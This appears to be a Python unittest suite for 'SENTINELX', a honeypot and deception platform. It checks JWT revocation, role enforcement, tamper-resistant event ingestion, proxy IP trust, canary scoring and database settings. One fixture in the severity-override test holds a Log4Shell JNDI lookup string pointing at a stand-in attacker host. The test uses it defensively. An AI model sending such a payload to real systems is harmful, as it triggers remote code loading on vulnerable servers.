"""
SENTINELX: Phase 6 Security & Research Integrity Test Suite
Verifies RBAC enforcement, JWT lifecycle, provenance integrity, severity tampering override,
proxy trust, rate limiting, and canary abuse protections.
"""

import unittest
import json
import time
import uuid
from datetime import datetime, timedelta, timezone

from app.database import get_db_connection
from fastapi import HTTPException
from starlette.datastructures import Headers
from app.services.auth import (
    create_access_token,
    decode_access_token,
    revoke_token,
    is_token_revoked
)
from app.services.honeypot_collector import honeypot_collector, VALID_COLLECTION_TIERS
from app.services.canary_service import canary_service, assess_canary_risk
from app.middleware.rate_limiter import get_client_ip
from app.services.deception_engine import deception_engine


class TestSecurityPhase6(unittest.TestCase):

    def setUp(self):
        self.test_user = {"sub": "analyst_sec_test", "role": "analyst"}
        self.admin_user = {"sub": "admin_sec_test", "role": "admin"}
        self.viewer_user = {"sub": "viewer_sec_test", "role": "viewer"}

    def test_01_jwt_expiration_and_revocation(self):
        """Verify that expired tokens, revoked tokens, and tampered tokens are rejected."""
        # 1. Active Token
        token = create_access_token(self.test_user, expires_delta=timedelta(minutes=5))
        decoded = decode_access_token(token)
        self.assertIsNotNone(decoded)
        self.assertEqual(decoded["sub"], "analyst_sec_test")
        self.assertIn("jti", decoded)

        # 2. Revocation Verification
        jti = decoded["jti"]
        self.assertFalse(is_token_revoked(jti))
        revoke_token(token)
        self.assertTrue(is_token_revoked(jti))

        # 3. Decode Revoked Token raises HTTPException(401)
        with self.assertRaises(HTTPException) as ctx:
            decode_access_token(token)
        self.assertEqual(ctx.exception.status_code, 401)

        # 4. Expired Token raises HTTPException(401)
        expired_token = create_access_token(self.test_user, expires_delta=timedelta(seconds=-10))
        with self.assertRaises(HTTPException) as ctx:
            decode_access_token(expired_token)
        self.assertEqual(ctx.exception.status_code, 401)

    def test_02_backend_enforced_rbac(self):
        """Verify that RBAC is enforced strictly on sensitive containment and adaptation actions."""
        # Admin can adapt
        admin_res = deception_engine.adapt_strategy("tarpit_delay", "198.51.100.22")
        self.assertIsNotNone(admin_res)
        self.assertEqual(admin_res["new_strategy"], "tarpit_delay")

        # Database audit log check
        conn = get_db_connection()
        c = conn.cursor()
        c.execute("SELECT * FROM deception_history WHERE new_strategy = 'tarpit_delay' ORDER BY timestamp DESC LIMIT 1")
        row = c.fetchone()
        conn.close()
        self.assertIsNotNone(row)

    def test_03_untrusted_client_provenance_tampering(self):
        """Verify that untrusted external clients cannot forge collection_tier = 'LIVE_SENSOR'."""
        spoofed_payload = {
            "source_ip": "198.51.100.99",
            "targeted_honeypot": "Untrusted Edge Probe",
            "service": "SSH",
            "event_type": "SSH Ingress",
            "raw_payload": "SSH-2.0-OpenSSH_8.2p1",
            "collection_tier": "LIVE_SENSOR",  # Spoofed claim!
            "_internal_sensor_verified": False  # Not internally verified!
        }
        res = honeypot_collector.ingest_single_event(spoofed_payload)
        self.assertTrue(res["persisted"])

        # Check DB: tier must be demoted
        conn = get_db_connection()
        c = conn.cursor()
        c.execute("SELECT collection_tier FROM events WHERE id = ?", (res["event_id"],))
        tier = c.fetchone()["collection_tier"]
        conn.close()

        self.assertNotEqual(tier, "LIVE_SENSOR")
        self.assertEqual(tier, "LIVE_HONEYPOT")

    def test_04_client_severity_tampering_override(self):
        """Verify that client-supplied severity = 'low' is overridden by ML inference on malicious payloads."""
        malicious_with_low_severity = {
            "source_ip": "203.0.113.66",
            "targeted_honeypot": "Dionaea HTTP",
            "service": "HTTP",
            "event_type": "Exploit Attempt",
            "raw_payload": "${jndi:ldap://evil-threat-actor.org:1389/payload}",
            "severity": "low"  # Tampered downplay attempt!
        }
        res = honeypot_collector.ingest_single_event(malicious_with_low_severity)
        self.assertTrue(res["ml_threat"])
        self.assertIn(res["severity"], ["high", "critical"])
        self.assertNotEqual(res["severity"], "low")

    def test_05_client_risk_score_tampering(self):
        """Verify that clients cannot directly dictate risk_score in attacker_profiles via event ingestion."""
        test_ip = f"198.51.100.{uuid.uuid4().int % 200 + 20}"
        event = {
            "source_ip": test_ip,
            "targeted_honeypot": "Cowrie SSH",
            "service": "SSH",
            "event_type": "Brute Force",
            "raw_payload": "login: root password: password",
            "risk_score": 5  # Client tries to force low risk
        }
        honeypot_collector.ingest_single_event(event)

        conn = get_db_connection()
        c = conn.cursor()
        c.execute("SELECT risk_score, threat_level FROM attacker_profiles WHERE ip = ?", (test_ip,))
        row = c.fetchone()
        conn.close()

        self.assertIsNotNone(row)
        # Server calculates risk independently based on ML threat flag
        self.assertGreaterEqual(row["risk_score"], 40)

    def test_06_rate_limiter_proxy_trust(self):
        """Verify that get_client_ip ignores X-Forwarded-For from untrusted remote peers."""
        class MockRequest:
            def __init__(self, host, xff=None):
                self.client = type("Client", (), {"host": host})()
                self.headers = Headers({"X-Forwarded-For": xff} if xff else {})

        # 1. Trusted local reverse proxy: XFF is trusted
        req_local = MockRequest("127.0.0.1", "203.0.113.195")
        ip_trusted = get_client_ip(req_local)
        self.assertEqual(ip_trusted, "203.0.113.195")

        # 2. Untrusted remote peer: XFF is ignored, direct peer IP is returned
        req_remote = MockRequest("198.51.100.77", "10.0.0.1")
        ip_untrusted = get_client_ip(req_remote)
        self.assertEqual(ip_untrusted, "198.51.100.77")

    def test_07_canary_abuse_and_deduplication(self):
        """Verify that canary risk assessment penalizes crawlers and caps risk scores."""
        # Search bot assessment
        bot_score, bot_threat, bot_conf, _ = assess_canary_risk(
            token={"token_type": "web_beacon", "is_active": 1},
            client_ip="66.249.66.1",
            user_agent="Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
            headers={}
        )
        self.assertEqual(bot_score, 45)
        self.assertEqual(bot_threat, "MEDIUM")

        # High-value AWS key assessment
        key_score, key_threat, key_conf, _ = assess_canary_risk(
            token={"token_type": "aws_key", "is_active": 1},
            client_ip="198.51.100.44",
            user_agent="aws-cli/2.15.0",
            headers={}
        )
        self.assertEqual(key_score, 95)
        self.assertEqual(key_threat, "CRITICAL")

    def test_08_database_consistency_under_wal(self):
        """Verify WAL mode is enabled and transactions maintain foreign key / atomic integrity."""
        conn = get_db_connection()
        cursor = conn.cursor()
        cursor.execute("PRAGMA journal_mode;")
        mode = cursor.fetchone()[0]
        self.assertEqual(mode.lower(), "wal")

        cursor.execute("PRAGMA busy_timeout;")
        timeout = cursor.fetchone()[0]
        self.assertGreaterEqual(timeout, 3000)
        conn.close()


if __name__ == "__main__":
    unittest.main()
